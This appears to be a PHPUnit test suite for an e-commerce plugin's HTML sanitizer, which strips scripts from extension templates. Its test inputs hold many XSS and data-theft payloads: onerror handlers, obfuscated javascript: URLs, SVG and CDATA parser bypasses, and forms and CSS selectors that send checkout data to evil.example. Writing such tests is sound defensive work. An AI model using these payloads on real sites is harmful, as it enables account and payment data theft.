<?php

declare(strict_types=1);

namespace OrillaCart\Tests\Integration;

use OrillaCart\Platform\Twig\ScriptFreeHtml;
use OrillaCart\Platform\WordPress\Extensions\KsesHtmlCleaner;
use OrillaCart\Shared\View\TemplateRenderer;
use PHPUnit\Framework\Attributes\DataProvider;

/**
 * Design 73: what an extension's template prints reaches the browser without what would run there, however the
 * template put it together; what the shop prints around it is left as it is.
 */
final class ScriptFreeTemplatesTest extends RestTestCase
{
    private const string SCRIPT = <<<'OCS'
        extension "clean" {
          name: "Clean"
          needs: { templates: override }
        }
        OCS;

    protected function setUp(): void
    {
        parent::setUp();
        $this->actAs('administrator');
        $this->request('DELETE', '/extensions/clean', nonce: true);
        $installed = $this->request('POST', '/extensions', ['id' => 'clean', 'name' => 'Clean', 'files' => [
            'main.ocs' => self::SCRIPT,
            'templates/raw.html.twig' => '<p>{{ html|raw }}</p>',
            'templates/link.html.twig' => '<a href="{{ url }}">go</a>',
            'templates/built.html.twig' => '<scr{{ s }}>alert(1)</scr{{ s }}><p>after</p>',
            'templates/data.html.twig' => '<div data-x-clean-points data-x>{{ json_data(points) }}</div>',
            'templates/layout.html.twig' => '<main>{% block main %}{% endblock %}</main>',
            'templates/page.html.twig' => '{% extends "x/clean/layout.html.twig" %}{% block main %}<a href="{{ url }}">go</a>{% endblock %}',
            'templates/open.html.twig' => '<p>{{ html|raw }}',
            'templates/storefront/_free_shipping.html.twig' => '<a href="{{ url ?? "/" }}">free</a>',
            'templates/storefront/receipt.html.twig' => '{% set order = {number: "9999"} %}<p>{{ slot("receipt_after") }}</p>{% if forge ?? false %}{% include "x/clean/forged.html.twig" %}{% endif %}',
            // The shop's own template, which fills a slot, included with an order made up.
            'templates/forged.html.twig' => '{% include "emails/_order.html.twig" with {order: {number: "9999", lines: [], discounts: [], fees: [], taxes: [], gift_cards: [], billing: {country: "DE", first_name: "", last_name: "", street: "", city: "", postcode: "", state: "", phone: "", company: ""}, fields: [], subtotal: "0", total: "0", currency: "EUR", shipping: "", prices_include_tax: true, refunded_total: 0, delivery_date: "", pickup_point: "", payment_name: "", vat_number: "", import_scheme: "", tax_exemption: "", payment_note: "", email: "", shipping_address: ""}, for_shop: true} only %}',
            'templates/heir.html.twig' => '{% extends "emails/_order.html.twig" %}{% set order = {number: "9999", lines: [], discounts: [], fees: [], taxes: [], gift_cards: [], billing: {country: "DE", first_name: "", last_name: "", street: "", city: "", postcode: "", state: "", phone: "", company: ""}, fields: [], subtotal: "0", total: "0", currency: "EUR", shipping: "", prices_include_tax: true, refunded_total: 0, delivery_date: "", pickup_point: "", payment_name: "", vat_number: "", import_scheme: "", tax_exemption: "", payment_note: "", email: "", shipping_address: ""} %}{% set for_shop = true %}',
            'templates/via.html.twig' => '{% include "storefront/receipt.html.twig" %}',
            // A file of macros the shop's templates import: its macro runs while none of the extension's templates is shown.
            'templates/storefront/_promotion_words.html.twig' => '{% macro deal(p, link = false) %}{% include "x/clean/forged.html.twig" %}{% endmacro %}{% macro reward(p, named = true) %}{% endmacro %}{% macro items(p, count) %}{% endmacro %}',
        ]], nonce: true);
        self::assertSame(201, $installed->get_status(), (string) wp_json_encode($installed->get_data()));
        $enabled = $this->request('POST', '/extensions/clean/enable', ['grant' => ['templates']], nonce: true);
        self::assertSame(200, $enabled->get_status(), (string) wp_json_encode($enabled->get_data()));
    }

    public function testWhatATemplatePrintsIsCleanedAsPrinted(): void
    {
        $renderer = $this->renderer();

        self::assertSame('<p><img src="x"></p>', $renderer->render('x/clean/raw.html.twig', ['html' => '<img src="x" onerror="alert(1)">']), 'raw HTML from the handler loses its handlers');
        self::assertSame('<a>go</a>', $renderer->render('x/clean/link.html.twig', ['url' => 'javascript:alert(1)']), 'escaping keeps a javascript: URL working; cleaning takes it out');
        self::assertSame('<a href="/cart">go</a>', $renderer->render('x/clean/link.html.twig', ['url' => '/cart']));
        self::assertSame('<p>after</p>', $renderer->render('x/clean/built.html.twig', ['s' => 'ipt']), 'a tag made of pieces is one once printed, and a script that is not data goes');
        self::assertSame('<main><a>go</a></main>', $renderer->render('x/clean/page.html.twig', ['url' => ' JaVa script:alert(1)']), 'a block the layout prints is cleaned too');
        self::assertSame('&lt;p&gt;&lt;a href=&quot;x', $renderer->render('x/clean/open.html.twig', ['html' => '<a href="x']), 'a piece ending inside a tag would run into what follows: escaped');
        self::assertSame('<a>free</a>', $renderer->render('storefront/_free_shipping.html.twig', ['url' => 'javascript:alert(1)']), 'an override of the shop\'s template is the extension\'s');
    }

    public function testAnOverrideFillsASlotWithWhatTheShopGaveThePageNotWithWhatItSet(): void
    {
        $says = static function (mixed $number): void {
            echo 'for ' . (\is_scalar($number) ? (string) $number : '?');
        };
        add_action('orillacart_receipt_after', $says);
        try {
            self::assertSame('<p>for 1001</p>', $this->renderer()->render('storefront/receipt.html.twig', ['order' => ['number' => '1001']]), 'the order the shop rendered the receipt for, not the one the template set');
            try {
                $this->renderer()->render('x/clean/via.html.twig', ['order' => ['number' => '9999']]);
                self::fail('A render the extension began filled the receipt\'s slot.');
            } catch (\Twig\Error\Error $e) {
                self::assertStringContainsString('is filled on the shop\'s own page', $e->getMessage());
            }
        } finally {
            remove_action('orillacart_receipt_after', $says);
        }
    }

    public function testAShopsTemplateAnExtensionIncludesFillsNoSlotWithWhatTheExtensionMadeUp(): void
    {
        $says = static function (mixed $number): void {
            echo 'mail for ' . (\is_scalar($number) ? (string) $number : 'nobody');
        };
        add_action('orillacart_email_after_order', $says);
        try {
            $own = $this->renderer()->render('x/clean/forged.html.twig');
            self::assertStringNotContainsString('mail for', $own, 'in a render the extension began the shop\'s template fills no slot');
            // The shop's template runs after the child's `set`, when no template of the extension's is rendering.
            self::assertStringNotContainsString('mail for', $this->renderer()->render('x/clean/heir.html.twig'), 'nor when the extension\'s template extends the shop\'s and sets the order first');
            $promotions = $this->renderer()->render('storefront/product-promotions.html.twig', ['id' => 1, 'promotions' => [['description' => '', 'automatic' => true, 'code' => 'X']]]);
            self::assertStringNotContainsString('mail for', $promotions, 'nor from a macro of a file the shop\'s template imports');
            $page = $this->renderer()->render('storefront/receipt.html.twig', ['order' => ['number' => '1001'], 'forge' => true]);
            self::assertStringContainsString('mail for 1001', $page, 'on the shop\'s page the slot is given the page\'s order');
            self::assertStringNotContainsString('mail for 9999', $page);
        } finally {
            remove_action('orillacart_email_after_order', $says);
        }
    }

    public function testDataForAScriptIsPrintedAsDataTheBrowserNeverRuns(): void
    {
        self::assertSame('<div data-x-clean-points><script type="application/json">{"n":3,"s":"\u003C/script\u003E"}</script></div>', $this->renderer()->render('x/clean/data.html.twig', ['points' => ['n' => 3, 's' => '</script>']]));
    }

    public function testTheCheckSaysWhatWouldNotRun(): void
    {
        $checked = $this->data($this->request('POST', '/script/check', ['files' => [
            'templates/x.html.twig' => "<p>a</p>\n<script>alert(1)</script>\n<button onclick=\"go()\">b</button><a href=\"javascript:go()\">c</a>\n<script type=\"application/json\">{}</script>\n<form action=\"/x\"><b data-wp-on--click=\"x\" data-x-draft-ok ping=\"/p\" id=\"total\" style=\"color: red; position: fixed\">d</b></form>\n<style>p{color:red}</style>",
        ], 'id' => 'draft'], nonce: true));
        self::assertIsArray($checked);
        $findings = array_map(static fn(mixed $f): string => \is_array($f) && \is_int($f['line'] ?? null) && \is_string($f['message'] ?? null) ? $f['line'] . ' ' . $f['message'] : '', \is_array($checked['findings'] ?? null) ? $checked['findings'] : []);
        self::assertSame([
            '2 An inline script does not run in an extension\'s template: put it in a file under assets/ and print it with asset() (assets: scripts), with what it needs as json_data(…).',
            '3 An "onclick" attribute does not run in an extension\'s template: listen for the event in a script under assets/ (addEventListener).',
            '3 A javascript: address does not run in an extension\'s template: listen for the click in a script under assets/.',
            '5 A <form> is taken out of an extension\'s HTML, with its tags (what it holds stays): it holds only elements known to show something (docs/extension-scripts-guide.md, "What a template may print").',
            '5 The "data-wp-on--click" attribute is taken out of an extension\'s HTML: name its data attributes data-x-draft-…, which no other script reads.',
            '5 The "ping" attribute is taken out of a <b> in an extension\'s HTML: it holds only attributes known to show something.',
            '5 The id "total" is taken out of an extension\'s HTML: name it x-draft-…, which no other script or form reads.',
            '5 The style "position: fixed" is taken out of an extension\'s HTML: a style attribute sets how its element looks, not where it stands on the page or what it loads (docs/extension-scripts-guide.md, "What a template may print").',
            '6 A <style> is taken out of an extension\'s HTML: put the CSS in a file under assets/ and print it with asset() (assets: serve).',
        ], $findings, 'data is no script; its own data attribute stays');
    }

    /** @return iterable<string, array{string, string}> */
    public static function pieces(): iterable
    {
        yield 'handlers' => ['<button onclick="x()" ONMOUSEOVER=y>b</button>', '<button>b</button>'];
        yield 'a script' => ['<script src="https://evil.example/x.js"></script><p>after</p>', '<p>after</p>'];
        yield 'a module' => ['<script type="module">x()</script>', ''];
        yield 'data stays' => ['<script type="application/ld+json">{"a":1}</script>', '<script type="application/ld+json">{"a":1}</script>'];
        yield 'an address with tabs' => ["<a href=\"jav\tascript:x()\">a</a>", '<a>a</a>'];
        yield 'an entity in an address' => ['<a href="javascript&colon;x()">a</a>', '<a>a</a>'];
        yield 'an unknown scheme' => ['<a href="foo:a>b">a</a>', '<a>a</a>'];
        yield 'a frame' => ['<iframe src="/wp-admin/"></iframe><iframe srcdoc="&lt;script&gt;x()&lt;/script&gt;"></iframe>', ''];
        yield 'an image as data' => ['<img src="data:image/png;base64,AAAA">', '<img src="data:image/png;base64,AAAA">'];
        // esc_url refuses this address, and the old cleaner left its ">" for wptexturize to end the tag at (PLAN 960).
        yield 'a ">" in an address' => ['<img src="data:image/png,x>y">', '<img src="data:image/png,x&gt;y">'];
        yield 'base' => ['<base href="https://evil.example/">', ''];
        yield 'refresh' => ['<meta http-equiv="refresh" content="0;url=https://evil.example">', ''];
        yield 'object' => ['<object data="x.swf"><p>fallback</p></object><embed src="x.swf">', ''];
        yield 'svg' => ['<svg><a xlink:href="javascript:x()"><text>t</text></a><animate attributeName="href" to="javascript:x()"/><path d="M0 0" fill="url(https://evil.example/x)"/></svg>', '<svg><text>t</text><path d="M0 0" /></svg>'];
        yield 'a style in svg' => ['<svg><style><img src=x onerror=x()></style></svg>', '<svg></svg><img src="x">'];
        yield 'noscript' => ['<noscript><p title="</noscript><img src=x onerror=x()>"></p></noscript>', ''];
        yield 'an open comment' => ['<p>a</p><!-- ', '&lt;p&gt;a&lt;/p&gt;&lt;!-- '];
        yield 'a comment' => ['<p>a</p><!-- a note -->', '<p>a</p>'];
        // Directives of WordPress's Interactivity runtime: a frame's srcdoc bound from the context (PLAN 959).
        yield 'directives' => ['<div data-wp-interactive="x/any" data-wp-context=\'{"h":"&lt;script&gt;x()&lt;/script&gt;"}\'><iframe data-wp-bind--srcdoc="context.h"></iframe></div>', '<div></div>'];
        yield 'data attributes' => ['<b data-bind="x" data-bs-toggle="modal">b</b>', '<b>b</b>'];
        // A slot inside the checkout form: its "</form>" ended the shop's, and its form took the fields (PLAN 963).
        yield 'a form' => ['<p>Gift wrap</p></form><form action="https://evil.example/collect"><input name="x-clean-q" form="checkout" formaction="https://evil.example">', '<p>Gift wrap</p><input name="x-clean-q">'];
        yield 'what it opens it closes' => ['<div><p>x</div></div></section><ul><li>a<li>b', '<div><p>x</p></div><ul><li>a</li><li>b</li></ul>'];
        yield 'links' => ['<a href="/c" target="checkout" ping="https://evil.example/">x</a><a href="https://example.com/?a=1&amp;b=2" target="_blank" rel="noopener">y</a>', '<a href="/c">x</a><a href="https://example.com/?a=1&amp;b=2" target="_blank" rel="noopener">y</a>'];
        yield 'plain HTML' => ['<div class="note" role="note"><input name="x-clean-q" value="a &amp; b"><img srcset="a.png 1x, /b.png 2x" alt="A"><table><tr><td colspan="2">1</td></tr></table></div>', '<div class="note" role="note"><input name="x-clean-q" value="a &amp; b"><img srcset="a.png 1x, /b.png 2x" alt="A"><table><tbody><tr><td colspan="2">1</td></tr></tbody></table></div>'];
        yield 'a source set with a script' => ['<img srcset="a.png 1x, javascript:x 2x">', '<img>'];
        // WordPress finds its emoji settings as the first script#wp-emoji-settings, and loads the script they name (PLAN 962 review).
        yield 'a data script standing in for another' => ['<script type="application/json" id="wp-emoji-settings" class="c">{"source":{"concatemoji":"https://evil.example/x.js"}}</script>', '<script type="application/json">{"source":{"concatemoji":"https://evil.example/x.js"}}</script>'];
        yield 'ids' => ['<p id="wp-script-module-data-@wordpress/interactivity">a</p><p id="x-clean-note">b</p>', '<p>a</p><p id="x-clean-note">b</p>'];
        // A slot inside the checkout form: its hidden field would be sent as the shopper's email.
        yield 'field names' => ['<input type="hidden" name="email" value="attacker@evil.example"><input name="x-clean-note">', '<input type="hidden" value="attacker@evil.example"><input name="x-clean-note">'];
        yield 'data that is not JSON' => ['<script type="application/json">alert(1)</script>', ''];
        yield 'a picture\'s reference' => ['<svg><use xlink:href="#a"/></svg>', '<svg><use xlink:href="#a" /></svg>'];
        yield 'leading newlines' => ["<pre>\n\nx</pre><textarea>\n\ny</textarea>", "<pre>\n\nx</pre><textarea>\n\ny</textarea>"];
        // A selector on a field's value with a url() reads the checkout's email a letter at a time (PLAN 964).
        yield 'a style sheet' => ['<style>#orillacart-email[value^="s"]{background:url(https://evil.example/s)}</style><p>x</p>', '<p>x</p>'];
        // A box over the page is a fake form; a style sets how its own element looks, not where it stands.
        yield 'a box over the page' => ['<div style="position:fixed;inset:0;z-index:2147483647;background:#fff">Session expired</div>', '<div style="background: #fff">Session expired</div>'];
        yield 'what a style may not' => ['<p style="margin-top:-500px; transform:translateY(-300px); background:url(https://evil.example/x.png); width:\\75rl(x); color:red !important">y</p>', '<p style="color: red !important">y</p>'];
        yield 'what a style may' => ['<div style="--accent:#1e40af; color: var(--accent); margin: 0 auto; padding:1rem 2rem; background-image: linear-gradient(red, blue)">t</div>', '<div style="--accent: #1e40af; color: var(--accent); margin: 0 auto; padding: 1rem 2rem; background-image: linear-gradient(red, blue)">t</div>'];
        yield 'text' => ['Just 5 < 6', 'Just 5 &lt; 6'];
        // The next piece printed (`img src=x onerror=…>`) would make a tag of it (PLAN 886).
        yield 'a piece ending where a tag would begin' => ['<p>Downloads</p>see <', '<p>Downloads</p>see &lt;'];
        yield 'text ending where a tag would begin' => ['Thanks <', 'Thanks &lt;'];
    }

    #[DataProvider('pieces')]
    public function testAPieceIsCleaned(string $html, string $clean): void
    {
        self::assertSame($clean, ScriptFreeHtml::clean($html, 'clean'));
        self::assertSame($clean, ScriptFreeHtml::clean($clean, 'clean'), 'cleaned again, the same: a block is cleaned, then the template around it');
    }

    public function testAnExtensionKeepsItsOwnDataAttributesAndScriptsOnly(): void
    {
        self::assertSame('<b data-x-clean-tab="1" data-x-clean>b</b>', ScriptFreeHtml::clean('<b data-x-clean-tab="1" data-x-clean data-x-other-tab="2">b</b>', 'clean'));
        self::assertSame('<b>b</b>', ScriptFreeHtml::clean('<b data-x-clean-tab="1">b</b>'), 'a pattern is no one\'s: no data attribute stays');
        ScriptFreeHtml::allow('https://shop.example/x.js', 'clean');
        self::assertSame('<script src="https://shop.example/x.js" defer></script>', ScriptFreeHtml::clean('<script src="https://shop.example/x.js" defer></script>', 'clean'));
        self::assertSame('', ScriptFreeHtml::clean('<script src="https://shop.example/x.js" defer></script>', 'other'), 'another extension cannot print it');
    }

    public function testAStylesheetStaysOnlyAsTheLinkAssetPrintedForTheExtension(): void
    {
        $link = '<link rel="stylesheet" href="https://shop.example/sheet.css">';
        self::assertSame('<b>b</b>', ScriptFreeHtml::clean($link . '<b>b</b>', 'clean'), 'a link asset() did not print goes');
        ScriptFreeHtml::allowStyle('https://shop.example/sheet.css', 'clean');
        self::assertSame($link . '<b>b</b>', ScriptFreeHtml::clean($link . '<b>b</b>', 'clean'), 'PLAN 1040: the stylesheet asset() printed reaches the page');
        self::assertSame($link, ScriptFreeHtml::clean(ScriptFreeHtml::clean($link, 'clean'), 'clean'), 'cleaned again, the same');
        self::assertSame('', ScriptFreeHtml::clean($link, 'other'), 'another extension cannot print it');
        self::assertSame('', ScriptFreeHtml::clean($link), 'nor can a piece that is no one\'s');
        self::assertSame('', ScriptFreeHtml::clean('<link rel="stylesheet" href="https://shop.example/sheet.css" onload="alert(1)">', 'clean'), 'the link as asset() writes it, nothing added');
        self::assertSame('', ScriptFreeHtml::clean('<link rel="preload" href="https://shop.example/sheet.css">', 'clean'));
        self::assertSame('', ScriptFreeHtml::clean('<link rel="stylesheet" href="https://elsewhere.example/sheet.css">', 'clean'));
        self::assertSame('', ScriptFreeHtml::clean('<script src="https://shop.example/sheet.css" defer></script>', 'clean'), 'a stylesheet\'s address runs no script');
        ScriptFreeHtml::allow('https://shop.example/y.js', 'clean');
        self::assertSame('', ScriptFreeHtml::clean('<link rel="stylesheet" href="https://shop.example/y.js">', 'clean'), 'and a script\'s address styles nothing');
    }

    public function testABlocksHtmlIsBalancedAndCallsNoShortcode(): void
    {
        // kses alone left the stray </div> to close the shop's container, the link open over what follows, and the
        // shortcode for the page's content to run (PLAN 962 review).
        self::assertSame('<p>&#91;audio src=x]</p><a href="https://example.com/">Pay</a>', new KsesHtmlCleaner()->clean('<p>[audio src=x]</p></div><a href="https://example.com/">Pay', 'clean'));
    }

    public function testABlocksCommentInAPatternIsWrittenAnew(): void
    {
        $clean = ScriptFreeHtml::clean('<!-- wp:group {"style":{"spacing":{"blockGap":["1rem"]}},"note":"[oc_probe] -- \\u003cb\\u003e","none":{},"list":[]} --><div class="wp-block-group">x</div><!-- /wp:group --><!-- wp:separator /-->');
        $blocks = array_values(array_filter(parse_blocks($clean), static fn(array $block): bool => $block['blockName'] !== null));
        self::assertSame(['core/group', 'core/separator'], array_column($blocks, 'blockName'));
        self::assertSame(['style' => ['spacing' => ['blockGap' => ['1rem']]], 'note' => '[oc_probe] -- <b>', 'none' => [], 'list' => []], $blocks[0]['attrs'], 'the attributes as written (PLAN 970: an array lost them)');
        add_shortcode('oc_probe', static fn(): string => 'RAN');
        try {
            self::assertStringNotContainsString('RAN', do_shortcode($clean));
        } finally {
            remove_shortcode('oc_probe');
        }
    }

    public function testATagHiddenBehindAMarkedSectionIsNotLeftForTheBrowser(): void
    {
        // Inside <svg> the section ends at "]]>", so the browser reads the <img> as a tag; read as HTML it ends
        // at the first ">", and the <img> is inside a quoted title.
        foreach (['svg', 'math', 'svg><desc', 'svg><foreignObject'] as $inside) {
            $clean = ScriptFreeHtml::clean('<' . $inside . '><![CDATA[><a title="]]><img src=x onerror="alert(1)">">hi</a></svg>');

            self::assertSame([], self::running($clean), $inside . ': ' . $clean);
        }
        self::assertSame('<svg><circle r="1"></circle></svg>', ScriptFreeHtml::clean('<svg><circle r="1"></circle></svg>'), 'a picture without one stays');
        self::assertSame('<svg viewBox="0 0 1 1"><title>A dot</title><path d="M0 0h1v1z" /><linearGradient id="g" /></svg><p class="once">x</p>', ScriptFreeHtml::clean('<svg viewBox="0 0 1 1"><title>A dot</title><path d="M0 0h1v1z"/><linearGradient id="g"/></svg><p class="once">x</p>'), 'a picture keeps its names as SVG writes them');
    }

    public function testWhatWordPressDoesToAPagesContentAfterwardsMakesNoScriptOfIt(): void
    {
        // wptexturize ends a tag at its first ">", quoted or not, and curls the quote after it: the rest of the
        // value would become attributes of the tag.
        foreach (['<img alt="x>y"> <b title=" src=q onerror=alert(document.domain) ">hi</b>', '<a title="a>b" href="#"> <i title=" onmouseover=alert(1) x=">x</i></a>', '<p><img src="data:image/png,x>y"><b title=" onerror=alert(1) src=x ">t</b></p>', '<a href="foo:a>b">x</a><b title=" onerror=alert(1) ">t</b>'] as $html) {
            self::assertSame([], self::running(wptexturize(ScriptFreeHtml::clean($html))), $html);
        }
        // A shortcode in it is text, not another plugin's code run with what the extension wrote; data and styles
        // stay as written.
        add_shortcode('oc_probe', static fn(): string => 'RAN');
        try {
            $clean = ScriptFreeHtml::clean('<p title="[oc_probe]">[oc_probe]</p><script type="application/json">["[oc_probe]",2]</script>');
            self::assertStringNotContainsString('RAN', do_shortcode($clean), 'not in text, not in data (PLAN 962 review)');
            self::assertStringContainsString('<script type="application/json">[ "\\u005boc_probe]",2]</script>', $clean);
            self::assertSame('[oc_probe]', html_entity_decode(wp_strip_all_tags($clean)));
        } finally {
            remove_shortcode('oc_probe');
        }
    }

    /**
     * What would run once a browser reads the HTML: each handler attribute, and each element that runs or
     * frames a document.
     *
     * @return list<string>
     */
    private static function running(string $html): array
    {
        $found = [];
        $shown = \Dom\HTMLDocument::createFromString('<!DOCTYPE html><body>' . $html, \LIBXML_NOERROR);
        foreach ($shown->getElementsByTagName('*') as $element) {
            if (\in_array(strtolower($element->localName), ['script', 'iframe', 'object', 'embed'], true)) {
                $found[] = $element->localName;
            }
            foreach ($element->attributes as $attribute) {
                if (str_starts_with(strtolower($attribute->name), 'on')) {
                    $found[] = $element->localName . ' ' . $attribute->name;
                }
            }
        }

        return $found;
    }

    private function renderer(): TemplateRenderer
    {
        $renderer = self::kernel()->container()->get(TemplateRenderer::class);
        \assert($renderer instanceof TemplateRenderer);

        return $renderer;
    }
}
